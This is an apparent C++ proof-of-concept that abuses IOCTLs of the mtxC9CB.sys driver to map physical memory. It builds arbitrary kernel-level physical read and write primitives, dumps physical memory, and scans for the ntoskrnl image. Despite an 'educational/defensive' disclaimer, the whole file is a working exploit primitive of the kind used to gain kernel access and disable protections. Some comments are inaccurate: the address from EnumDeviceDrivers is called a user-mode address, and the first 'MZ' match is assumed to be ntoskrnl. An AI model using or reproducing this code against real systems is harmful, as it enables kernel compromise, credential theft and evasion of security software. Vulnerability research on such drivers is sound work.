// mtxC9CB.sys - Kernel Memory Read/Write via Physical Memory Mapping
// This is for educational/defensive purposes only.
//
// Compile with: cl /EHsc /O2 poc.cpp /link /LARGEADDRESSAWARE

#include <windows.h>
#include <winioctl.h>
#include <stdio.h>
#include <stdint.h>
#include <psapi.h>

#define DEVICE_SYMLINK    L"\\\\.\\DosMtxVxd"
#define IOCTL_MAP_PHYS    0x9C40644C
#define IOCTL_UNMAP_PHYS  0x9C406450
#define PAGE_SIZE         0x1000

#pragma pack(push, 1)
typedef struct {
    uint64_t PhysicalAddress;
    uint32_t Size;
    uint32_t Flags;
} PHYS_MAP_INPUT;

typedef struct {
    uint64_t VirtualAddress;
} PHYS_MAP_OUTPUT;
#pragma pack(pop)

// IOCTL wrapper for MapPhysicalMemory
uint64_t MapPhys(HANDLE h, uint64_t pa, uint32_t size, uint32_t flags)
{
    PHYS_MAP_INPUT in = { pa, size, flags };
    PHYS_MAP_OUTPUT out = { 0 };
    DWORD ret = 0;
    if (DeviceIoControl(h, IOCTL_MAP_PHYS, &in, sizeof(in), &out, sizeof(out), &ret, NULL))
        return out.VirtualAddress;
    return 0;
}

// IOCTL wrapper for UnmapPhysicalMemory
BOOL UnmapPhys(HANDLE h, uint64_t va)
{
    DWORD ret = 0;
    return DeviceIoControl(h, IOCTL_UNMAP_PHYS, &va, sizeof(va), NULL, 0, &ret, NULL);
}

// Read physical memory
BOOL ReadPhys(HANDLE h, uint64_t pa, void* buf, uint32_t size)
{
    uint64_t va = MapPhys(h, pa, size, 0);
    if (!va) return FALSE;
    memcpy(buf, (void*)va, size);
    UnmapPhys(h, va);
    return TRUE;
}

// Write physical memory
BOOL WritePhys(HANDLE h, uint64_t pa, const void* buf, uint32_t size)
{
    uint64_t va = MapPhys(h, pa, size, 0);
    if (!va) return FALSE;
    memcpy((void*)va, buf, size);
    UnmapPhys(h, va);
    return TRUE;
}

// Get ntoskrnl.exe base address in our own process (user-mode VA)
uint64_t GetNtoskrnlBase(void)
{
    // Use EnumDeviceDrivers to get ntoskrnl base
    LPVOID drivers[1024];
    DWORD needed = 0;
    if (!EnumDeviceDrivers(drivers, sizeof(drivers), &needed))
        return 0;

    // First entry is typically ntoskrnl.exe
    return (uint64_t)drivers[0];
}

// Scan physical memory for a byte pattern
uint64_t FindPatternInPhys(HANDLE h, uint64_t startPa, uint64_t endPa,
                           const uint8_t* pattern, size_t patternLen)
{
    const size_t CHUNK = 0x200000; // 2MB chunks
    uint8_t* buf = (uint8_t*)VirtualAlloc(NULL, CHUNK, MEM_COMMIT, PAGE_READWRITE);
    if (!buf) return 0;

    for (uint64_t pa = startPa; pa < endPa; pa += CHUNK) {
        if (!ReadPhys(h, pa, buf, (DWORD)CHUNK))
            continue;

        for (size_t off = 0; off < CHUNK - patternLen; off++) {
            if (memcmp(buf + off, pattern, patternLen) == 0) {
                uint64_t found = pa + off;
                printf("[+] Pattern found at PA=0x%016llX\n", found);
                VirtualFree(buf, 0, MEM_RELEASE);
                return found;
            }
        }

        printf("    Scanned PA=0x%016llX...\r", pa);
    }

    printf("\n");
    VirtualFree(buf, 0, MEM_RELEASE);
    return 0;
}

// Hex dump helper
void HexDump(const void* data, size_t size, uint64_t baseAddr)
{
    const uint8_t* bytes = (const uint8_t*)data;
    for (size_t i = 0; i < size; i += 16) {
        printf("  0x%016llX  ", baseAddr + i);
        for (size_t j = 0; j < 16; j++) {
            if (i + j < size) printf("%02X ", bytes[i + j]);
            else printf("   ");
        }
        printf(" ");
        for (size_t j = 0; j < 16 && i + j < size; j++) {
            uint8_t c = bytes[i + j];
            printf("%c", (c >= 0x20 && c < 0x7F) ? c : '.');
        }
        printf("\n");
    }
}

void FindNtoskrnl(HANDLE h)
{
    printf("\nFinding ntoskrnl.exe in physical memory...\n");

    // ntoskrnl.exe starts with "MZ" (0x4D5A)
    uint8_t mzPattern[] = { 0x4D, 0x5A };
    uint64_t ntosPa = FindPatternInPhys(h, 0x100000, 0x10000000, mzPattern, 2);

    if (ntosPa) {
        printf("\n[+] ntoskrnl PE header at PA=0x%016llX\n", ntosPa);
        uint8_t header[0x200] = { 0 };
        if (ReadPhys(h, ntosPa, header, sizeof(header))) {
            HexDump(header, 0x100, ntosPa);
        }
    }
}

void ReadKernelData(HANDLE h)
{
    printf("\nReading arbitrary kernel data...\n");

    // Reads 256 bytes from physical address 0x1000.
    uint8_t buffer[256] = { 0 };
    if (ReadPhys(h, 0x1000, buffer, sizeof(buffer))) {
        printf("Physical memory at 0x00001000:\n");
        HexDump(buffer, sizeof(buffer), 0x1000);
    }
}

int main(void)
{
    HANDLE hDevice = CreateFileW(DEVICE_SYMLINK,
        GENERIC_READ | GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);

    if (hDevice == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to open device. Is the driver loaded?\n");
        printf("    Error code: %lu\n", GetLastError());
        return 1;
    }
    printf("[+] Device opened successfully.\n");

    uint64_t ntosBase = GetNtoskrnlBase();
    if (ntosBase) {
        printf("[+] ntoskrnl.exe user-mode base: 0x%016llX\n", ntosBase);
    }

    // Run demos
    ReadKernelData(hDevice);
    FindNtoskrnl(hDevice);

	// Close the device handle
    CloseHandle(hDevice);
    return 0;
}
